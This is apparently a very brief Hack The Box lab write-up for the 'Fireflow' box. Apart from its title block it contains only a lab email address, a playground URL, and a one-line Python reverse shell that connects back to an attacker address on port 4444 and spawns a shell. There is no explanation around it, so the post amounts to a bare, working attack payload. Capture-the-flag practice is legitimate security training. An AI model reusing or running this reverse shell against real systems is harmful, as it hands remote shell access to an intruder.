---
title: HTB Labs - Fireflow Writeup
excerpt: A simple writeup on solving Fireflow box on HTB Labs
date: 2026-08-28
tags:
  - cybersecurity
  - htb-labs
  - challenges
---
`ops@fireflow.htb`

`https://flow.fireflow.htb/playground/7d84d636-af65-42e4-ac38-26e867052c25`

```
import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"10.10.15.242\",4444));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty; pty.spawn(\"sh\")
```